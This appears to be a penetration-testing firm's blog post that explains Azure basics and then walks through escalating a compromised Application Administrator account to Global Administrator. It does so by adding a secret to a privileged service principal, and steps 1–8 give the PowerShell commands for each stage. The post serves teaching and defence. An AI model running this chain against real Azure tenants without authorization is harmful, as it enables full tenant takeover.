In this blog, we will look at a variation of a real-world attack path to escalate our privileges from a compromised Application Administrator account in Azure to Global admin through a service principal.

Before diving into the attack’s details, let us understand some Azure basics to help us further down the path.

# **What is Azure?**

Microsoft’s Azure is a cloud computing platform. It provides various services, which include storage, virtual machines, and databases. It allows individuals and organizations to run applications and store data in a secure, scalable environment without investing heavily in hardware or infrastructure management.

Azure offers users a vast selection of services. Let’s look at some of the most notable ones:

**1. Compute services:** It comprised Virtual machines, Kubernetes, Azure Functions etc.

**2. Storage services:** Blob storage, File storage, Disk storage, and Archive storage.

**3. Database services:** Azure SQL Database, Azure Cosmos DB, Azure Database for MySQL, and more.

**4. Networking services:** Azure Virtual Network, Azure Load Balancer, Azure Application Gateway etc.

**5. Security services:** It entails Azure Security Center, Azure Active Directory, Azure Key Vault, and more.

**6. Machine Learning services:** Azure offers several AI and machine learning services, for example, Azure Machine Learning, Cognitive Services, and more.

**7. Internet of Things (IoT) services:** Azure IoT Edge, Azure IoT Hub etc 

**Hierarchy of Azure**

Let us now look at the hierarchy of Azure AD.

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/28d6af7f-11bc-4254-8d95-ba46e791c6ce)

**8. Tenant:** A tenant is a dedicated instance of Azure AD that an organization receives when they sign up for the service. The top-level container in Azure represents a single organization or entity. A tenant is tied to a specific Azure AD directory and, therefore, is used to manage access and resources for that directory.

**9. Management Group:** A management group is a container that helps you manage access, policies, and compliance across multiple subscriptions. Therefore, these management groups aim to provide a way to apply governance controls and hierarchically manage resources.

**10. Subscription:** Subscriptions manage bills and control access to Azure resources. You can create multiple subscriptions within a single tenant, and each subscription can have different billing and access control settings.

**11. Resource Group:** Resource groups organize resources, apply policies, and control resource access. This way, you can create multiple resource groups within a subscription, and each resource group can have different access control and policies.

**12. Resource:** A resource is an individual component used to provision and manage services in Azure. Some examples of resources include virtual machines, storage accounts, databases, web apps, or any other component used to build and run applications in Azure.

## **Azure Permission Model**

Azure provides a robust and flexible permission model that allows organizations to manage access to their Azure resources and services. The model is based on a hierarchical structure starting with the Azure tenant, representing an organization’s identity in Azure.

Within the tenant, global admins have full administrative access to all resources and services, including creating new subscriptions and managing users and groups. Global admins can also assign roles to users and groups within the tenant, controlling their access to resources and services.

Subscriptions are the next level in the hierarchy and represent Azure resources and services grouping. Within a subscription, there are several built-in roles,

> * **Reader** – allows users to view resources but not make changes and the

> * **Contributor** – allows users to manage resource

> * **Owner** – full access to all resources within the subscription and can manage other roles and access controls within the subscription

Apart from the built-in roles, organizations can create roles that give granular access to certain resources or services. You can use the role-based access control (RBAC) system in Azure to create custom roles. This system lets organizations set their own permissions and access controls.

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/8a21896e-4a98-4285-858a-9921ace88028)

## **Applications**

An Azure Application is an application or service signed up with Azure Active Directory and used to access Azure resources. Registering an app with Azure AD allows you to set the scopes and permissions to use Azure resources. You can also change the settings for the application’s authentication and authorization.

In Azure AD, you create a Service Principal as an identity for an application. The application uses this Service Principal in order to authenticate itself while accessing Azure resources. Whenever you register an application with Azure AD, the system automatically creates a Service Principal for that application. This Service Principal grants the application access to Azure resources, based on the defined permissions and scopes in the application registration. To authenticate, the Service Principal uses a Client ID and a secret.

Here, in our ‘MYAPP’ application, the Application (client) ID refers to the Application ‘MyApp’ ID while the Object ID of the app is the Service Principal ID.

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/c0689974-9ba2-4d4a-997e-3eef7a7d751b)

### **Azure Privilege Escalation Via Service Principal Abuse**

Now let us look at a real word scenario with a common attack path and its exploitation.

> * We already have an already compromised user account APPADMIN.

> * An account could be compromised in several ways, including phishing attacks, weak passwords, unsecured network connections, and vulnerabilities in applications or systems.

> * Upon further enumeration, it was observed that this account has the Application Administrator role assigned to it.

The role of the application administrator is to create, manage and keep an eye on all aspects of the apps hosted on the Azure platform. A user having this role has full control over all the Azure-hosted apps

The following discussed is the role of application administrator –
 
1) With the credentials of the compromised user account, let us connect to Azure from PowerShell. Note that we would require [Az](https://www.powershellgallery.com/packages/Az/9.6.0) and [AzureAD](https://www.powershellgallery.com/packages/AzureAD/2.0.2.140) modules installed in PowerShell

`$UserID = "USER@DOMAIN"`
`$TenantID = "TENANT_ID"`
`$Password = ConvertTo-SecureString 'PASSWORD' -AsPlainText -Force`
`$Cred = New-Object System.Management.Automation.PSCredential($UserID, $Password)`
`Connect-AzureAD -Credential $Cred -TenantID $TenantID`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/09a40084-143f-4393-b8fb-b98129e57e2a)

2) We can verify that the user is, in fact, an Application Administrator

`Get-AzureADUser | ?{$_.UserPrincipalName -eq "USER@DOMAIN"} # Checking object ID of user`
`Get-AzureADDirectoryRole | ?{$_.DisplayName -eq 'Application Administrator'}`
`Get-AzureADDirectoryRoleMember -ObjectId "OBJECT_ID" #Comparing Object ID of Application Administrator Member to the user`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/bacde7d6-e046-47bb-be5d-2b2b3f0c1ccf)

We can confirm that the compromised account APPADMIN is indeed an application Administrator.

3) Using Azurehound, we can observe a direct path to Global Administrator from the compromised account APPADMIN

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/e7cec9bf-3fd9-49ac-912c-3e21b76e21f7)

This is because one of the applications (and service principal), MYAPP, has been assigned the Privileged Role Admin role.

If a service principal needs privileged access to Azure resources like storage accounts, virtual machines, or databases, it can be assigned the PRA role. The PRA role allows an application configure security policies, manage resource access, and create and manage Azure roles and permissions. Installing software, configuring network settings, and managing user accounts require this level of access.

This is critical because a Privileged Role Administrator can grant any other admin role to another principal at the tenant level. This includes granting access to high-level roles such as Global Administrator, Billing Administrator, or Security Administrator.

4) Let us verify the PRA role for the service principal MYAPP

`Get-AzureADDirectoryRole | ?{$_.DisplayName -eq 'Privileged Role Administrator'}`
`Get-AzureADDirectoryRoleMember -ObjectId "OBJECT_ID"`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/63b274c4-4c87-402c-a2a2-071e3f532eea)

The service principal MYAPP has been assigned the Privilege Role Administrator role. We can also confirm that the user APPADMIN is not the owner of the application

`Get-AzureADApplication #Get target app Object ID `
`Get-AzureADApplicationOwner -ObjectId "OBJECT_ID" #Get App Owner`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/a3932a3e-b120-4ccd-8e55-88733186ffcd)

Since the compromised user is not the owner of the application, we need the privileges of the service principal to escalate to Global Admin.

5) Because of the Application Administrator role, the user APPADMIN can assign a new credential to the application MYAPP’s service principal

`$secret = New-AzureADApplicationPasswordCredential -ObjectId "OBJECT_ID"`
`$secret.value`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/bbc22b23-0a1c-4943-bba8-622e2c3fd84b)

6) Now we log out as the user APPADMIN and authenticate to the tenant as the MYAPP service principal with the newly created credential

`Disconnect-AzureAD`

`$ApplicationID = "APP_ID"`
`$TenantID = "TENANT_ID"`
`$Password = ConvertTo-SecureString $secret.value -AsPlainText -Force`
`$Cred = New-Object System.Management.Automation.PSCredential($ApplicationID, $Password)`
`Connect-AzAccount -Credential $Cred -TenantID $TenantID -ServicePrincipal`

`$context = [Microsoft.Azure.Commands.Common.Authentication.Abstractions.AzureRmProfileProvider]::Instance.Profile.DefaultContext`
`$token = [Microsoft.Azure.Commands.Common.Authentication.AzureSession]::Instance.AuthenticationFactory.Authenticate($context.Account, $context.Environment, $context.Tenant.Id.ToString(), $null, [Microsoft.Azure.Commands.Common.Authentication.ShowDialog]::Never, $null, "https://graph.windows.net").AccessToken`

`Connect-AzureAD -AadAccessToken $token -AccountId $context.Account.Id -TenantId $context.tenant.id`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/26397e1e-ade2-4c5c-aefc-33177fedc6f7)

7) Once connected as the service principal, we can leverage its Privilege Role Administrator role to grant the user APPADMIN a Global Administrator role

`Get-AzureADDirectoryRole | ?{$_.DisplayName -eq 'Global Administrator'}`
`Get-AzureADUser | ?{$_.DisplayName -eq 'AppAdmin'} #Getting object ID of Appadmin`
`Add-AzureADDirectoryRoleMember -RefObjectId "OBJECT_ID_APPADMIN" -ObjectId "OBJECT_ID_GA" # Adding App Admin to GA`

![image](https://github.com/Redfox-Secuirty/Azure-Privilege-Escalation-Via-Service-Principal/assets/173128884/62dfa286-d037-4fc5-b552-28a5b6c87556)

8) We can see that the user APPADMIN has been added to the Global Administrators group

This is how we can use critical Azure roles to escalate our privilege via a service principal.

By partnering with Redfox Security, you’ll get the best security and technical skills to execute a practical and thorough penetration test. Our offensive security experts have years of experience assisting organizations in protecting their digital assets through [Penetration Testing Services](https://redfoxsec.com/services/). To schedule a call with one of our technical specialists, call 1-800-917-0850 now.

[Redfox Security](https://redfoxsec.com/) is a diverse network of expert security consultants with a global mindset and a collaborative culture. We proudly deliver robust security solutions with data-driven, research-based, and manual testing methodologies.

“Join us on our journey of growth and development by signing up for our comprehensive [courses](https://training.redfoxsec.com/).”

### **TL;DR: [Walkthrough](https://youtu.be/G3neSE_L32o)**

**References**

> * https://posts.specterops.io/azure-privilege-escalation-via-service-principal-abuse-210ae2be2a5

> * https://dirkjanm.io/azure-ad-privilege-escalation-application-admin

> * https://www.netspi.com/webinars/lunch-learn-webinar-series/adventures-in-azure-privilege-escalation

> * https://www.youtube.com/watch?v=QwVApszlIdY
